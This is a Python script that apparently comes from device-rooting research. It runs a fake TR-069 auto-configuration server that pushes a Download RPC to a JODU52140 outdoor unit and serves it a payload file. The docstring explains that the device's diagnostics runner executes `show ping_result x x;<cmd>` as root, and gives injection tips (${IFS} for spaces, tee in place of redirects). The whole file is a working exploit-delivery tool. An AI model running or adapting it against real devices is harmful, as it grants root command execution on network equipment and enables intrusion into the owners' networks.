#!/usr/bin/env python3
"""Fake TR-069 server (ACS) for the JODU52140 self-test root vector.

The ODU's cwmpc dials its acs_url about once a minute. Once armed (touch
/tmp/acs_arm), the next Inform gets a Download RPC pointing back here, and
the file it then fetches is parsed line-by-line by the ODU's diagnostics
runner: `show ping_result x x;<cmd>` runs <cmd> as root, with ${IFS} for
spaces. `>` writes nothing — the runner already appends an output redirect,
so write files with `| tee`.

    python3 fake_acs.py [port] [base-url]
    payload:  $PAYLOAD (default /tmp/selfTest_diagnostics_pwn)
    arm flag: $ARM     (default /tmp/acs_arm)
    log:      $ACS_LOG (default /tmp/fake_acs.log)

base-url is the URL the ODU fetches, e.g. http://192.168.225.50:7547 — the
default is this machine's address on the way to $ODU_IP (192.168.225.1).
If the ODU reaches you through NAT or forwards, pass the address it sees.
"""
import http.server, socketserver, re, sys, time, os, socket

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 7547
PAYLOAD_PATH = os.environ.get('PAYLOAD', '/tmp/selfTest_diagnostics_pwn')
ARM = os.environ.get('ARM', '/tmp/acs_arm')
LOG = open(os.environ.get('ACS_LOG', '/tmp/fake_acs.log'), 'a', buffering=1)


def log(*a):
    m = ' '.join(str(x) for x in a)
    print(m)
    LOG.write(time.strftime('%H:%M:%S ') + m + '\n')


def self_ip():
    """The local address that faces the ODU (a UDP connect sends nothing)."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((os.environ.get('ODU_IP', '192.168.225.1'), 80))
        return s.getsockname()[0]
    finally:
        s.close()


if len(sys.argv) > 2:
    BASE = sys.argv[2].rstrip('/') + '/'
else:
    try:
        BASE = 'http://%s:%d/' % (self_ip(), PORT)
    except OSError as e:
        sys.exit("can't find this machine's address toward the ODU (%s) — pass it: python3 fake_acs.py %d http://<this-pc>:%d/" % (e, PORT, PORT))
PAYLOAD_URL = BASE + 'selfTest_diagnostics_pwn'

SOAP_HDR = '<?xml version="1.0" encoding="UTF-8"?>\n'
ENV = '<soap-env:Envelope xmlns:soap-env="http://schemas.xmlsoap.org/soap/envelope/" xmlns:cwmp="urn:dslforum-org:cwmp-1-2">'

INFORM_RESP = (SOAP_HDR + ENV +
    '<soap-env:Body><cwmp:InformResponse><MaxEnvelopes>1</MaxEnvelopes></cwmp:InformResponse>'
    '</soap-env:Body></soap-env:Envelope>')

TC_RESP = (SOAP_HDR + ENV +
    '<soap-env:Body><cwmp:TransferCompleteResponse /></soap-env:Body></soap-env:Envelope>')


def download(key):
    return (SOAP_HDR + ENV +
        f'<soap-env:Body><cwmp:Download><CommandKey>{key}</CommandKey>'
        f'<FileType>3 Vendor Configuration File</FileType><URL>{PAYLOAD_URL}</URL>'
        '<Username></Username><Password></Password><FileSize>0</FileSize>'
        '<TargetFileName></TargetFileName><DelaySeconds>0</DelaySeconds>'
        '<SuccessURL></SuccessURL><FailureURL></FailureURL>'
        '</soap-env:Download></soap-env:Body></soap-env:Envelope>')


RQ_N = [100]  # CommandKey rotation: cwmpc dedupes completed keys
QUEUE = []


class Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'

    def _reply(self, body, ctype='text/xml; charset="utf-8"'):
        b = body if isinstance(body, bytes) else body.encode()
        self.send_response(200)
        self.send_header('Content-Type', ctype)
        self.send_header('Content-Length', str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def do_GET(self):
        # cwmpc fetches the diagnostics payload over plain HTTP
        log('GET', self.path)
        if 'selfTest_diagnostics' in self.path:
            data = open(PAYLOAD_PATH, 'rb').read()
            log('  -> serving payload (%d bytes)' % len(data))
            self._reply(data, 'application/octet-stream')
        else:
            self._reply('')

    def do_POST(self):
        n = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(n).decode('utf-8', 'replace') if n else ''
        log('POST len', n)
        if n:
            log('  body:', re.sub(r'\s+', ' ', body)[:2500])
        if 'TransferComplete' in body:
            log('  -> TransferCompleteResponse  *** FILE DELIVERED ***')
            self._reply(TC_RESP)
        elif 'Inform' in body:
            log('  -> InformResponse')
            self._reply(INFORM_RESP)
        elif QUEUE or os.path.exists(ARM):
            if not QUEUE:
                RQ_N[0] += 1
                QUEUE.append(('Download selfTest_diagnostics #%d' % RQ_N[0], download('pwn%d' % RQ_N[0])))
                os.remove(ARM)
            name, req = QUEUE.pop(0)
            log('  ->', name)
            self._reply(req)
        else:
            log('  -> 204 (queue empty)')
            self._reply('')

    def log_message(self, fmt, *a):
        pass


socketserver.ThreadingTCPServer.allow_reuse_address = True
srv = socketserver.ThreadingTCPServer(('0.0.0.0', PORT), Handler)
log('fake ACS on :%d, payload URL %s (arm with: touch %s)' % (PORT, PAYLOAD_URL, ARM))
srv.serve_forever()
